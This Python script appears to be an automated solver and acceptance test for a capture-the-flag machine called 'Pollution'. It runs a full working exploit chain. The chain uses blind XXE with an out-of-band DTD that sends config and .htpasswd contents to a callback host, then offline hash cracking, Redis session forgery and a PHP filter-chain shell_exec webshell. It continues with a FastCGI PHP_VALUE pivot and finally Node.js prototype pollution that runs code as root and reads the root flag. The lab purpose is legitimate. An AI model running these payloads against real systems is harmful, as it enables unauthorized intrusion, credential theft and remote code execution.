#!/usr/bin/env python3
from __future__ import annotations

import base64
import json
import os
import re
import shlex
import secrets
import socket
import subprocess
import tempfile
import threading
import time
import urllib.parse
import xml.etree.ElementTree as ET
from html.parser import HTMLParser
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer

import requests
from php_filter_chain_generator import generate_filter_chain

BASE = "http://collect.trytopwn.test"
FORUM = "http://forum.collect.trytopwn.test"
DEVELOPERS = "http://developers.collect.trytopwn.test"
CALLBACK_HOST = "pollution-attacker"
CALLBACK_PORT = 8001
EXPECTED_WEB = os.environ["EXPECTED_WEB_FLAG"]
EXPECTED_USER = os.environ["EXPECTED_USER_FLAG"]
EXPECTED_ROOT = os.environ["EXPECTED_ROOT_FLAG"]
POLLUTION_MODE = os.environ.get("POLLUTION_MODE", "root")
if POLLUTION_MODE not in {"web", "user", "root"}:
    raise SystemExit("POLLUTION_MODE must be web, user or root")


def check(condition: bool, message: str) -> None:
    if not condition:
        raise AssertionError(message)
    print("[PASS] " + message, flush=True)


class Inputs(HTMLParser):
    def __init__(self):
        super().__init__()
        self.values = {}

    def handle_starttag(self, tag, attrs):
        if tag.lower() != "input":
            return
        item = dict(attrs)
        name = item.get("name")
        if name:
            self.values[name] = item.get("value", "")


class CallbackState:
    file_path = "/var/www/collect/public/config.php"
    data = None
    event = threading.Event()


class CallbackHandler(BaseHTTPRequestHandler):
    def do_GET(self):
        if self.path == "/xxe.dtd":
            dtd = (
                f'<!ENTITY % file SYSTEM "php://filter/convert.base64-encode/resource={CallbackState.file_path}">\n'
                f'<!ENTITY % eval "<!ENTITY &#x25; exfil SYSTEM \'http://{CALLBACK_HOST}:{CALLBACK_PORT}/exfil?%file;\'>">\n'
                '%eval;\n%exfil;\n'
            )
            body = dtd.encode()
            self.send_response(200)
            self.send_header("Content-Type", "application/xml")
            self.send_header("Content-Length", str(len(body)))
            self.end_headers()
            self.wfile.write(body)
            return
        if self.path.startswith("/exfil?"):
            CallbackState.data = urllib.parse.unquote(self.path.split("?", 1)[1])
            CallbackState.event.set()
            self.send_response(204)
            self.end_headers()
            return
        self.send_response(404)
        self.end_headers()

    def log_message(self, *_):
        pass


def start_callback_server() -> ThreadingHTTPServer:
    server = ThreadingHTTPServer(("0.0.0.0", CALLBACK_PORT), CallbackHandler)
    threading.Thread(target=server.serve_forever, daemon=True).start()
    return server


def get_role_token() -> str:
    forum = requests.Session()
    page = forum.get(FORUM + "/member.php?action=register", timeout=15)
    check(page.status_code == 200, "MyBB registration page is available")
    parser = Inputs()
    parser.feed(page.text)
    if "agree" in parser.values:
        agreement_fields = dict(parser.values)
        agreement_fields.update({"action": "register", "step": "agreement"})
        page = forum.post(FORUM + "/member.php", data=agreement_fields, timeout=15, allow_redirects=True)
        check(page.status_code == 200 and "regsubmit" in page.text, "MyBB terms agreement opens the registration form")
        parser = Inputs()
        parser.feed(page.text)
    username = "forum_" + secrets.token_hex(4)
    password = "Forum-CI-" + secrets.token_urlsafe(10)
    email = username + "@example.test"
    fields = dict(parser.values)
    fields.update({
        "action": "do_register",
        "step": "registration",
        "username": username,
        "password": password,
        "password2": password,
        "email": email,
        "email2": email,
        "regsubmit": fields.get("regsubmit", "Submit Registration"),
    })
    registered = forum.post(FORUM + "/member.php", data=fields, timeout=20, allow_redirects=True)
    check(registered.status_code == 200 and bool(forum.cookies.get("mybbuser")), "MyBB registration creates and authenticates a member")
    login_page = forum.get(FORUM + "/member.php?action=login", timeout=15)
    login_parser = Inputs()
    login_parser.feed(login_page.text)
    login_fields = dict(login_parser.values)
    login_fields.update({"action": "do_login", "username": username, "password": password, "remember": "yes"})
    logged_in = forum.post(FORUM + "/member.php", data=login_fields, timeout=15, allow_redirects=True)
    check(logged_in.status_code == 200, "MyBB member login completes")

    direct_upload = forum.get(FORUM + "/uploads/proxy_history.txt", timeout=15)
    check(direct_upload.status_code in (403, 404), "Burp history cannot be fetched directly from the uploads directory")
    board = forum.get(FORUM + "/forumdisplay.php?fid=2", timeout=15)
    check("I had problems with the Pollution API" in board.text, "Employee forum contains the API investigation thread")
    thread_ids = re.findall(r"showthread\.php\?tid=(\d+)", board.text)
    attachment_id = None
    for tid in thread_ids:
        thread = forum.get(FORUM + "/showthread.php?tid=" + tid, timeout=15)
        if "I had problems with the Pollution API" in thread.text:
            match = re.search(r"attachment\.php\?aid=(\d+)", thread.text)
            if match:
                attachment_id = match.group(1)
                break
    check(attachment_id is not None, "API investigation thread exposes its real MyBB attachment")
    attachment = forum.get(FORUM + "/attachment.php?aid=" + attachment_id, timeout=15)
    check(attachment.status_code == 200 and b"<items" in attachment.content, f"Registered employee can download the Burp history (HTTP {attachment.status_code}; body={attachment.text[:240]!r})")
    export = ET.fromstring(attachment.content)
    for request_node in export.findall(".//request"):
        if not request_node.text:
            continue
        raw = base64.b64decode("".join(request_node.text.split())).decode("utf-8", "replace")
        match = re.search(r"token=([a-f0-9]{32})", raw)
        if match:
            return match.group(1)
    raise AssertionError("role-management token not present in the downloaded Burp history")


def register_main_user() -> requests.Session:
    session = requests.Session()
    page = session.get(BASE + "/register", timeout=10)
    check(page.status_code == 200, "Collect registration page renders")
    username = "ci_" + secrets.token_hex(4)
    password = "CI-Pollution-" + secrets.token_urlsafe(10)
    result = session.post(BASE + "/register", data={
        "action": "register",
        "username": username,
        "password": password,
        "display_name": "Pollution CI Tester",
    }, timeout=10, allow_redirects=True)
    check(result.status_code == 200 and "Account created" in result.text, "Collect registration creates an account")
    login = session.post(BASE + "/login", data={
        "action": "login",
        "username": username,
        "password": password,
    }, timeout=10, allow_redirects=True)
    check(login.status_code == 200, "Collect login succeeds")
    check(bool(session.cookies.get("PHPSESSID")), "Collect issues a PHPSESSID")
    return session


def promote_collect_account(session: requests.Session, role_token: str) -> None:
    response = session.post(BASE + "/set/role/admin", data={"token": role_token}, timeout=10, allow_redirects=False)
    check(response.status_code == 302 and response.headers.get("Location") == "/admin",
          "Burp token grants the Collect account administrative access")
    admin = session.get(BASE + "/admin", timeout=10)
    check(admin.status_code == 200 and "Manage API" in admin.text, "Collect admin API console is available")


def register_internal_api_user(session: requests.Session) -> tuple[str, str]:
    username = "api_" + secrets.token_hex(4)
    password = "Api-CI-" + secrets.token_urlsafe(12)
    xml = (
        '<?xml version="1.0" encoding="UTF-8"?>'
        '<root><method>POST</method><uri>/auth/register</uri>'
        f'<user><username>{username}</username><password>{password}</password></user></root>'
    )
    response = session.post(BASE + "/api", data={"manage_api": xml}, timeout=15)
    check(response.status_code == 200 and response.json().get("Status") == "Ok",
          "Collect XML proxy creates a real internal API account")
    return username, password


def read_file_via_xxe(session: requests.Session, server: ThreadingHTTPServer, file_path: str) -> str:
    CallbackState.file_path = file_path
    CallbackState.data = None
    CallbackState.event.clear()
    xml = (
        '<?xml version="1.0"?>'
        '<!DOCTYPE root [<!ENTITY % remote SYSTEM "http://'
        + CALLBACK_HOST + ':' + str(CALLBACK_PORT)
        + '/xxe.dtd">%remote;]>'
        '<root><method>GET</method><uri>/documentation</uri></root>'
    )
    response = session.post(BASE + "/api", data={"manage_api": xml}, timeout=20)
    check(response.status_code == 200, "XML API accepts the request containing the external DTD")
    check(CallbackState.event.wait(10), f"PHP XML parser performs OOB entity resolution for {file_path}")
    decoded = base64.b64decode(CallbackState.data).decode("utf-8", "replace")
    check(bool(decoded), f"XXE returns non-empty content for {file_path}")
    return decoded


def crack_developer_basic_auth(htpasswd: str) -> tuple[str, str]:
    line = next((item.strip() for item in htpasswd.splitlines() if item.strip()), "")
    username, separator, encoded = line.partition(":")
    check(bool(separator) and encoded.startswith("$apr1$"), "XXE discloses an Apache APR1 Basic Auth hash")
    parts = encoded.split("$")
    check(len(parts) == 4 and parts[1] == "apr1", "Developer password hash uses Apache APR1/MD5 crypt")
    salt = parts[2]
    with open("/tests/passwords.txt", encoding="utf-8") as candidates:
        for candidate in candidates:
            password = candidate.strip()
            if not password:
                continue
            result = subprocess.run(
                ["openssl", "passwd", "-apr1", "-salt", salt, password],
                text=True, capture_output=True, check=True, timeout=5
            )
            if result.stdout.strip() == encoded:
                check(True, "Offline wordlist recovery obtains the developer Basic Auth password")
                return username, password
    raise AssertionError("developer Basic Auth hash was not recovered with the supplied test wordlist")


def reuse_redis_session(session: requests.Session, redis_password: str, developer_auth: tuple[str, str]) -> str:
    session_id = session.cookies.get("PHPSESSID")
    key = "PHPREDIS_SESSION:" + session_id
    result = subprocess.run([
        "redis-cli", "-h", "pollution-target", "-p", "6379", "-a", redis_password,
        "SET", key, "auth|b:1;"
    ], text=True, capture_output=True, timeout=10)
    check(result.returncode == 0 and "OK" in result.stdout, "Redis session record is modified")
    response = requests.get(
        DEVELOPERS + "/index.php?page=home",
        auth=developer_auth,
        cookies={"PHPSESSID": session_id},
        timeout=15
    )
    check(response.status_code == 200 and "Integration overview" in response.text,
          "The reused PHPSESSID opens the developers portal")
    check(EXPECTED_WEB in response.text, "Developer integration record reveals the Web Flag")
    return session_id


FILTER_CHAIN = None

def run_www_command(session_id: str, command: str, developer_auth: tuple[str, str]) -> str:
    global FILTER_CHAIN
    if FILTER_CHAIN is None:
        code = "<?=shell_exec($_GET[0])?>"
        encoded = base64.b64encode(code.encode()).decode().replace("=", "")
        FILTER_CHAIN = generate_filter_chain(encoded)
    response = requests.get(
        DEVELOPERS + "/index.php",
        params={"page": FILTER_CHAIN, "0": command},
        auth=developer_auth,
        cookies={"PHPSESSID": session_id},
        timeout=40
    )
    check(response.status_code == 200, f"PHP filter-chain include request returns HTTP {response.status_code}: {response.text[:500]!r}")
    return response.text


def get_www_data_shell(session_id: str, developer_auth: tuple[str, str]) -> None:
    output = run_www_command(session_id, "id", developer_auth)
    check("uid=33(www-data)" in output, "PHP filter-chain inclusion executes as www-data")


def ssh_args(key_path: str) -> list[str]:
    return [
        "ssh", "-i", key_path,
        "-o", "IdentitiesOnly=yes",
        "-o", "StrictHostKeyChecking=no",
        "-o", "UserKnownHostsFile=/dev/null",
        "-o", "LogLevel=ERROR",
        "-o", "ConnectTimeout=5",
    ]


def run_victor_php(session_id: str, php_code: str, developer_auth: tuple[str, str]) -> str:
    payload_b64 = base64.b64encode(php_code.encode()).decode()
    bash_script = (
        "PAYLOAD_B64=" + shlex.quote(payload_b64) + "\n"
        + "PHP_VALUE=\"allow_url_include=1\"$'\\n'\"allow_url_fopen=1\"$'\\n'"
        + "\"auto_prepend_file='data://text/plain\\;base64,$PAYLOAD_B64'\"\n"
        + "env -i PHP_VALUE=\"$PHP_VALUE\" "
        + "SCRIPT_FILENAME=/var/www/developers/public/index.php "
        + "SCRIPT_NAME=/var/www/developers/public/index.php "
        + "REQUEST_URI='/index.php?page=home' "
        + "QUERY_STRING='page=home' "
        + "HTTP_HOST=developers.collect.trytopwn.test "
        + "REQUEST_METHOD=POST "
        + "/usr/bin/cgi-fcgi -bind -connect 127.0.0.1:9000"
    )
    remote_command = "bash -c " + shlex.quote(bash_script)
    output = run_www_command(session_id, remote_command, developer_auth)
    if "TTP_FASTCGI_UID=" not in output and "TTP_NODE_STATUS=" not in output:
        print("DEBUG FastCGI response tail:", output[-1800:], flush=True)
    check("Content-type:" in output or "Status:" in output,
          "www-data can submit a real FastCGI request to the victor pool")
    return output


def verify_victor_fastcgi(session_id: str, developer_auth: tuple[str, str]) -> None:
    php_code = (
        "<?php "
        "echo '\\nTTP_FASTCGI_UID=' . posix_geteuid() . '\\n'; "
        "echo 'TTP_USER_FLAG=' . trim(file_get_contents('/home/victor/user.txt')) . '\\n'; "
        "?>"
    )
    output = run_victor_php(session_id, php_code, developer_auth)
    check("TTP_FASTCGI_UID=1002" in output,
          "FastCGI executes PHP code in the victor UID context")
    check("TTP_USER_FLAG=" + EXPECTED_USER in output,
          "Victor FastCGI context reads the fixed User Flag")


def exploit_node_prototype_pollution(session_id: str, api_user: str, api_password: str, db_password: str, developer_auth: tuple[str, str]) -> None:
    db_password_php = db_password.replace("\\", "\\\\").replace("'", "\\'")
    api_user_php = api_user.replace("\\", "\\\\").replace("'", "\\'")
    api_password_php = api_password.replace("\\", "\\\\").replace("'", "\\'")

    login_php = (
        "<?php "
        "$d=new mysqli('127.0.0.1','webapp_user','" + db_password_php + "','pollution_api');"
        "$d->query(\"UPDATE users SET role='admin' WHERE username='" + api_user_php + "'\");"
        "$c=curl_init('http://127.0.0.1:3000/auth/login');"
        "curl_setopt_array($c,[CURLOPT_RETURNTRANSFER=>1,CURLOPT_POST=>1,"
        "CURLOPT_HTTPHEADER=>['Content-Type: application/json'],"
        "CURLOPT_POSTFIELDS=>'{\"username\":\"" + api_user_php + "\",\"password\":\"" + api_password_php + "\"}']);"
        "$j=json_decode(curl_exec($c),true);"
        "file_put_contents('/tmp/pollution-api.jwt',$j['Header']['x-access-token']??'');"
        "echo 'TTP_JWT_READY='.(filesize('/tmp/pollution-api.jwt')>0?'yes':'no');"
        "?>"
    )
    login_output = run_victor_php(session_id, login_php, developer_auth)
    check("TTP_JWT_READY=yes" in login_output,
          "Victor context promotes the internal API account and obtains an administrator JWT")

    js = (
        "require('fs').writeFileSync('/tmp/pollution-root-proof',"
        "process.getuid()+':'+require('fs').readFileSync('/root/root.txt','utf8'))//"
    )
    js_php = js.replace("\\", "\\\\").replace("'", "\\'")
    send_php = (
        "<?php "
        "$t=trim(file_get_contents('/tmp/pollution-api.jwt'));"
        "$b='{\"text\":\"ci\",\"__proto__\":{\"shell\":\"/proc/self/exe\","
        "\"argv0\":\"" + js_php + "\",\"NODE_OPTIONS\":\"--require /proc/self/cmdline\"}}';"
        "$c=curl_init('http://127.0.0.1:3000/admin/messages/send');"
        "curl_setopt_array($c,[CURLOPT_RETURNTRANSFER=>1,CURLOPT_POST=>1,"
        "CURLOPT_HTTPHEADER=>['Content-Type: application/json','x-access-token: '.$t],"
        "CURLOPT_POSTFIELDS=>$b]);"
        "$r=curl_exec($c);$s=curl_getinfo($c,CURLINFO_RESPONSE_CODE);"
        "echo 'TTP_NODE_STATUS='.$s.';TTP_NODE_BODY='.base64_encode((string)$r);"
        "?>"
    )
    send_output = run_victor_php(session_id, send_php, developer_auth)
    check("TTP_NODE_STATUS=200" in send_output,
          "Victor-context PHP request reaches the loopback Node API and submits the polluted message")

    proof_php = (
        "<?php "
        "if(is_file('/tmp/pollution-root-proof')){"
        "echo 'TTP_ROOT_PROOF=' . base64_encode(file_get_contents('/tmp/pollution-root-proof'));"
        "} else { echo 'TTP_ROOT_PROOF=PENDING'; } "
        "?>"
    )
    proof = ""
    for _ in range(30):
        proof = run_victor_php(session_id, proof_php, developer_auth)
        if "TTP_ROOT_PROOF=" in proof and "PENDING" not in proof:
            break
        time.sleep(1)
    encoded_proof = re.search(r"TTP_ROOT_PROOF=([A-Za-z0-9+/=]+)", proof)
    check(encoded_proof is not None, "Node child process created the root proof file")
    decoded_proof = base64.b64decode(encoded_proof.group(1)).decode("utf-8", "replace")
    check(decoded_proof.startswith("0:") and EXPECTED_ROOT in decoded_proof,
          "Node.js prototype pollution executes as container root and reads the fixed Root Flag")


def main() -> None:
    server = start_callback_server()
    key_path = os.path.join(tempfile.mkdtemp(prefix="pollution-ci-"), "victor_ed25519")
    try:
        print("[1/6] Collect and employee forum", flush=True)
        account = register_main_user()
        role_token = get_role_token()
        promote_collect_account(account, role_token)
        api_user = api_password = None
        if POLLUTION_MODE == "root":
            api_user, api_password = register_internal_api_user(account)

        print("[2/6] Blind XXE, source disclosure and credential recovery", flush=True)
        disclosed_config = read_file_via_xxe(account, server, "/var/www/collect/public/config.php")
        db_match = re.search(r"COLLECT_DB_PASS\s*=\s*['\"]([^'\"]+)['\"]", disclosed_config)
        redis_match = re.search(r"auth=([^'\"]+)", disclosed_config)
        check(db_match is not None, "XXE-disclosed configuration contains the database credential")
        check(redis_match is not None, "XXE-disclosed configuration contains the Redis credential")
        db_password = db_match.group(1)
        redis_password = redis_match.group(1)

        htpasswd = read_file_via_xxe(account, server, "/var/www/developers/public/.htpasswd")
        developer_auth = crack_developer_basic_auth(htpasswd)

        print("[3/6] Redis-backed session manipulation", flush=True)
        session_id = reuse_redis_session(account, redis_password, developer_auth)
        if POLLUTION_MODE == "web":
            print("ACCEPTANCE PASS: Pollution Web Challenge stopped after the exact Web Flag", flush=True)
            return

        print("[4/6] PHP filter chain and FastCGI pivot", flush=True)
        get_www_data_shell(session_id, developer_auth)
        verify_victor_fastcgi(session_id, developer_auth)
        if POLLUTION_MODE == "user":
            print("ACCEPTANCE PASS: Pollution User Challenge stopped after the exact User Flag", flush=True)
            return

        print("[5/6] Node.js prototype pollution", flush=True)
        exploit_node_prototype_pollution(session_id, api_user, api_password, db_password, developer_auth)

        print("[6/6] Full-chain acceptance", flush=True)
        print("Pollution complete player-path E2E: PASS", flush=True)
        print("ACCEPTANCE PASS: Pollution Root Challenge completed from a clean target", flush=True)
    finally:
        server.shutdown()


if __name__ == "__main__":
    main()
